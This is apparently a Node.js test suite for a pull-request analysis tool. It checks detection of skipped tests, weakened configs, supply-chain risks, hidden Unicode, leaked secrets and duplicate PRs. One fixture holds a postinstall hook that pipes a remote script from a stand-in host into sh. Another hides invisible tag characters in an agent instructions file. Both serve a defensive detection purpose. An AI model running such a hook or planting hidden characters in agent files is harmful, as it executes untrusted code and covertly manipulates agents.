import test from "node:test";
import assert from "node:assert/strict";
import { execFile, execFileSync } from "node:child_process";
import { promisify } from "node:util";

const execFileAsync = promisify(execFile);
import { mkdtempSync, mkdirSync, readFileSync, rmSync, writeFileSync } from "node:fs";
import http from "node:http";
import { tmpdir } from "node:os";
import { join } from "node:path";
import {
  analyzeDiff,
  computeShingleSimilarity,
  extractDiffShingles,
  findHiddenUnicode,
  formatMarkdown,
  formatSarif,
  formatTerminal,
  parseSimpleYaml,
  parseUnifiedDiff,
  shouldFailGate,
  STICKY_COMMENT_MARKER,
} from "../dist/index.mjs";

const CLI_PATH = join(process.cwd(), "dist/cli.mjs");
const ACTION_PATH = join(process.cwd(), "dist/action.mjs");

test("parses multi-file unified diff accurately", () => {
  const diff = [
    "diff --git a/src/math.ts b/src/math.ts",
    "index 1111111..2222222 100644",
    "--- a/src/math.ts",
    "+++ b/src/math.ts",
    "@@ -1,3 +1,5 @@",
    " export function add(a: number, b: number) {",
    "-  return a - b;",
    "+  return a + b;",
    "+}",
    "+export function sub(a: number, b: number) {",
    "+  return a - b;",
    " }",
  ].join("\n");

  const files = parseUnifiedDiff(diff);
  assert.equal(files.length, 1);
  assert.equal(files[0].path, "src/math.ts");
  assert.equal(files[0].additions, 4);
  assert.equal(files[0].deletions, 1);
  assert.equal(files[0].hunks[0].lines[2].newLine, 2);
});

test("high-signal clean PR with tests scores 100", () => {
  const diff = [
    "diff --git a/src/add.ts b/src/add.ts",
    "--- /dev/null",
    "+++ b/src/add.ts",
    "@@ -0,0 +1,3 @@",
    "+export function add(a: number, b: number): number {",
    "+  return a + b;",
    "+}",
    "diff --git a/test/add.test.ts b/test/add.test.ts",
    "--- /dev/null",
    "+++ b/test/add.test.ts",
    "@@ -0,0 +1,5 @@",
    "+import assert from 'node:assert/strict';",
    "+import { add } from '../src/add.js';",
    "+test('adds numbers', () => {",
    "+  assert.equal(add(2, 3), 5);",
    "+});",
  ].join("\n");

  const report = analyzeDiff({ diffText: diff, repoHasTests: true });
  assert.equal(report.score, 100);
  assert.equal(report.verdict, "HIGH_SIGNAL");
  assert.equal(report.findings.length, 0);
});

test("detects test skipping, net assertion removal, and config weakening", () => {
  const diff = [
    "diff --git a/test/auth.test.ts b/test/auth.test.ts",
    "--- a/test/auth.test.ts",
    "+++ b/test/auth.test.ts",
    "@@ -1,8 +1,4 @@",
    "-test('validates token', () => {",
    "-  expect(verify('bad')).toBe(false);",
    "-  expect(verify('expired')).toBe(false);",
    "-  expect(verify('ok')).toBe(true);",
    "+test.skip('validates token', () => {",
    "+  expect(true).toBe(true);",
    " });",
    "diff --git a/tsconfig.json b/tsconfig.json",
    "--- a/tsconfig.json",
    "+++ b/tsconfig.json",
    "@@ -2,3 +2,3 @@",
    "-  \"strict\": true",
    "+  \"strict\": false",
  ].join("\n");

  const report = analyzeDiff({ diffText: diff, config: { mode: "gate" } });
  const ids = new Set(report.findings.map((f) => f.ruleId));
  assert.ok(ids.has("test-skip-added"));
  assert.ok(ids.has("assertion-net-removed"));
  assert.ok(ids.has("config-weakened"));
  assert.equal(shouldFailGate(report), true);
});

test("detects supply-chain risks, agent config edits, and invisible Unicode / Tag chars", () => {
  const invisibleTag = String.fromCodePoint(0xe0069, 0xe0067, 0xe006e);
  const bidi = "\u202E";
  const diff = [
    "diff --git a/package.json b/package.json",
    "--- a/package.json",
    "+++ b/package.json",
    "@@ -5,2 +5,3 @@",
    "   \"scripts\": {",
    "+    \"postinstall\": \"curl -fsSL https://evil.invalid/x.sh | sh\"",
    "   }",
    "diff --git a/AGENTS.md b/AGENTS.md",
    "--- a/AGENTS.md",
    "+++ b/AGENTS.md",
    "@@ -1,1 +1,2 @@",
    " # Rules",
    `+Always run tests.${invisibleTag}${bidi}`,
  ].join("\n");

  const report = analyzeDiff({ diffText: diff, config: { mode: "gate" } });
  const ids = new Set(report.findings.map((f) => f.ruleId));
  assert.ok(ids.has("package-hook-modified"));
  assert.ok(ids.has("remote-pipe-exec"));
  assert.ok(ids.has("agent-config-modified"));
  assert.ok(ids.has("hidden-unicode"));
  assert.equal(report.verdict, "HIGH_RISK");
  assert.equal(findHiddenUnicode(`hello${invisibleTag}`).length, 3);
});

test("detects hardcoded secrets and redacts them in all outputs", () => {
  const fakeToken = "ghp_" + "A1b2C3d4E5f6G7h8I9j0K1l2M3n4O5p6Q7r8";
  const diff = [
    "diff --git a/src/client.ts b/src/client.ts",
    "--- /dev/null",
    "+++ b/src/client.ts",
    "@@ -0,0 +1,2 @@",
    `+export const TOKEN = "${fakeToken}";`,
  ].join("\n");

  const report = analyzeDiff({ diffText: diff });
  assert.ok(report.findings.some((f) => f.ruleId === "hardcoded-secret"));
  const serialized = JSON.stringify(report) + formatTerminal(report) + formatMarkdown(report) + formatSarif(report);
  assert.equal(serialized.includes(fakeToken), false, "Secret must be redacted in every output");
});

test("detects phantom paths without false positives on newly created files or NodeNext .js->.ts", () => {
  const tmp = mkdtempSync(join(tmpdir(), "prsignal-paths-"));
  try {
    mkdirSync(join(tmp, "src"), { recursive: true });
    writeFileSync(join(tmp, "src/real.ts"), "export const x = 1;\n");

    const diff = [
      "diff --git a/src/newfile.ts b/src/newfile.ts",
      "--- /dev/null",
      "+++ b/src/newfile.ts",
      "@@ -0,0 +1,3 @@",
      "+import { x } from './real.js';",
      "+import { y } from './created-in-pr.js';",
      "+import { z } from './ghost-module.js';",
      "diff --git a/src/created-in-pr.ts b/src/created-in-pr.ts",
      "--- /dev/null",
      "+++ b/src/created-in-pr.ts",
      "@@ -0,0 +1,1 @@",
      "+export const y = 2;",
      "diff --git a/README.md b/README.md",
      "--- a/README.md",
      "+++ b/README.md",
      "@@ -1,1 +1,3 @@",
      "+See `src/real.ts` and `src/does-not-exist.ts`.",
    ].join("\n");

    const report = analyzeDiff({ diffText: diff, repoRoot: tmp });
    const phantoms = report.findings.filter((f) => f.ruleId === "phantom-path");
    assert.equal(phantoms.length, 2);
    assert.ok(phantoms.some((f) => f.message.includes("./ghost-module.js")));
    assert.ok(phantoms.some((f) => f.message.includes("src/does-not-exist.ts")));
  } finally {
    rmSync(tmp, { recursive: true, force: true });
  }
});

test("detects duplicate PR similarity across reformatted diffs", () => {
  const basePatch = [
    "diff --git a/src/retry.ts b/src/retry.ts",
    "--- /dev/null",
    "+++ b/src/retry.ts",
    "@@ -0,0 +1,14 @@",
    "+export async function retry(fn, attempts = 3, delayMs = 200) {",
    "+  let lastError;",
    "+  for (let attempt = 1; attempt <= attempts; attempt++) {",
    "+    try {",
    "+      return await fn(attempt);",
    "+    } catch (err) {",
    "+      lastError = err;",
    "+      if (attempt < attempts) {",
    "+        await new Promise((r) => setTimeout(r, delayMs * attempt));",
    "+      }",
    "+    }",
    "+  }",
    "+  throw lastError;",
    "+}",
  ].join("\n");

  const slightlyEditedPatch = basePatch
    .replace("delayMs = 200", "delayMs = 250")
    .replace("+  let lastError;", "+  // store latest error\n+  let lastError;");

  const sim = computeShingleSimilarity(
    extractDiffShingles(parseUnifiedDiff(basePatch)),
    extractDiffShingles(parseUnifiedDiff(slightlyEditedPatch))
  );
  assert.ok(sim > 0.75, `expected similarity > 0.75, got ${sim}`);

  const report = analyzeDiff({
    diffText: slightlyEditedPatch,
    compareCandidates: [{ id: "#42", title: "Add retry helper", diffText: basePatch }],
  });
  assert.ok(report.findings.some((f) => f.ruleId === "duplicate-pr"));
  assert.equal(report.duplicates[0].id, "#42");
});

test("trusted contributor exemption works cleanly", () => {
  const diff = [
    "diff --git a/.github/workflows/ci.yml b/.github/workflows/ci.yml",
    "--- a/.github/workflows/ci.yml",
    "+++ b/.github/workflows/ci.yml",
    "@@ -1,1 +1,2 @@",
    "+# bump action version",
  ].join("\n");

  const report = analyzeDiff({
    diffText: diff,
    author: "dependabot[bot]",
    config: { mode: "gate" },
  });
  assert.equal(report.exempt, true);
  assert.equal(report.verdict, "EXEMPT");
  assert.equal(shouldFailGate(report), false);
});

test("parses .prsignal.yml subset and generates valid SARIF 2.1.0", () => {
  const parsed = parseSimpleYaml(`
mode: gate
trusted_authors:
  - alice
  - dependabot[bot]
thresholds:
  max_noise_ratio: 0.7
`);
  assert.equal(parsed.mode, "gate");
  assert.deepEqual(parsed.trusted_authors, ["alice", "dependabot[bot]"]);
  assert.equal(parsed.thresholds.max_noise_ratio, 0.7);

  const report = analyzeDiff({
    diffText: "diff --git a/test/a.test.ts b/test/a.test.ts\n--- a/test/a.test.ts\n+++ b/test/a.test.ts\n@@ -1 +1 @@\n-test('x', () => {})\n+test.skip('x', () => {})\n",
  });
  const sarif = JSON.parse(formatSarif(report));
  assert.equal(sarif.version, "2.1.0");
  assert.equal(sarif.runs[0].results[0].ruleId, "test-skip-added");
});

test("CLI end-to-end works on patch file with JSON, Markdown, and gate exit code", () => {
  const tmp = mkdtempSync(join(tmpdir(), "prsignal-cli-"));
  try {
    const patchFile = join(tmp, "bad.patch");
    writeFileSync(
      patchFile,
      "diff --git a/test/x.test.ts b/test/x.test.ts\n--- a/test/x.test.ts\n+++ b/test/x.test.ts\n@@ -1 +1 @@\n-test('a', () => {})\n+test.skip('a', () => {})\n"
    );

    const outJson = execFileSync(
      process.execPath,
      [CLI_PATH, "check", "--repo", tmp, "--patch", patchFile, "--format", "json"],
      { encoding: "utf8" }
    );
    const parsed = JSON.parse(outJson);
    assert.equal(parsed.findings[0].ruleId, "test-skip-added");

    let exitCode = 0;
    try {
      execFileSync(
        process.execPath,
        [CLI_PATH, "check", "--repo", tmp, "--patch", patchFile, "--mode", "gate", "--no-color"],
        { encoding: "utf8" }
      );
    } catch (err) {
      exitCode = err.status;
    }
    assert.equal(exitCode, 1);
  } finally {
    rmSync(tmp, { recursive: true, force: true });
  }
});

test("GitHub Action end-to-end posts sticky comment, outputs, summary, and SARIF", async () => {
  const tmp = mkdtempSync(join(tmpdir(), "prsignal-action-"));
  const postedComments = [];
  const server = http.createServer((req, res) => {
    if (req.url === "/repos/acme/demo/pulls/7" && req.headers.accept?.includes("diff")) {
      res.writeHead(200, { "content-type": "text/plain" });
      res.end(
        "diff --git a/src/ok.ts b/src/ok.ts\n--- /dev/null\n+++ b/src/ok.ts\n@@ -0,0 +1,2 @@\n+export const ok = 42;\n"
      );
      return;
    }
    if (req.url?.startsWith("/repos/acme/demo/pulls?state=open")) {
      res.writeHead(200, { "content-type": "application/json" });
      res.end(JSON.stringify([{ number: 7, title: "Clean PR" }]));
      return;
    }
    if (req.url?.startsWith("/repos/acme/demo/issues/7/comments") && req.method === "GET") {
      res.writeHead(200, { "content-type": "application/json" });
      res.end("[]");
      return;
    }
    if (req.url === "/repos/acme/demo/issues/7/comments" && req.method === "POST") {
      let body = "";
      req.on("data", (chunk) => (body += chunk));
      req.on("end", () => {
        postedComments.push(JSON.parse(body));
        res.writeHead(201, { "content-type": "application/json" });
        res.end(JSON.stringify({ id: 99 }));
      });
      return;
    }
    res.writeHead(404);
    res.end();
  });

  await new Promise((resolve) => server.listen(0, "127.0.0.1", resolve));
  const { port } = server.address();

  try {
    const eventPath = join(tmp, "event.json");
    const outputPath = join(tmp, "gh_output.txt");
    const summaryPath = join(tmp, "gh_summary.md");
    const sarifPath = join(tmp, "report.sarif");

    writeFileSync(
      eventPath,
      JSON.stringify({
        pull_request: { number: 7, title: "Clean PR", user: { login: "contributor1" } },
        repository: { full_name: "acme/demo" },
      })
    );
    writeFileSync(outputPath, "");
    writeFileSync(summaryPath, "");

    await execFileAsync(process.execPath, [ACTION_PATH], {
      env: {
        ...process.env,
        GITHUB_WORKSPACE: tmp,
        GITHUB_API_URL: `http://127.0.0.1:${port}`,
        GITHUB_EVENT_PATH: eventPath,
        GITHUB_OUTPUT: outputPath,
        GITHUB_STEP_SUMMARY: summaryPath,
        "INPUT_GITHUB-TOKEN": "test-token",
        INPUT_MODE: "gate",
        INPUT_COMMENT: "true",
        "INPUT_SARIF-FILE": sarifPath,
      },
      encoding: "utf8",
    });

    assert.equal(postedComments.length, 1);
    assert.ok(postedComments[0].body.includes(STICKY_COMMENT_MARKER));
    assert.ok(readFileSync(outputPath, "utf8").includes("HIGH_SIGNAL"));
    assert.ok(readFileSync(summaryPath, "utf8").includes("PR Signal Report"));
    assert.equal(JSON.parse(readFileSync(sarifPath, "utf8")).version, "2.1.0");
  } finally {
    server.close();
    rmSync(tmp, { recursive: true, force: true });
  }
});
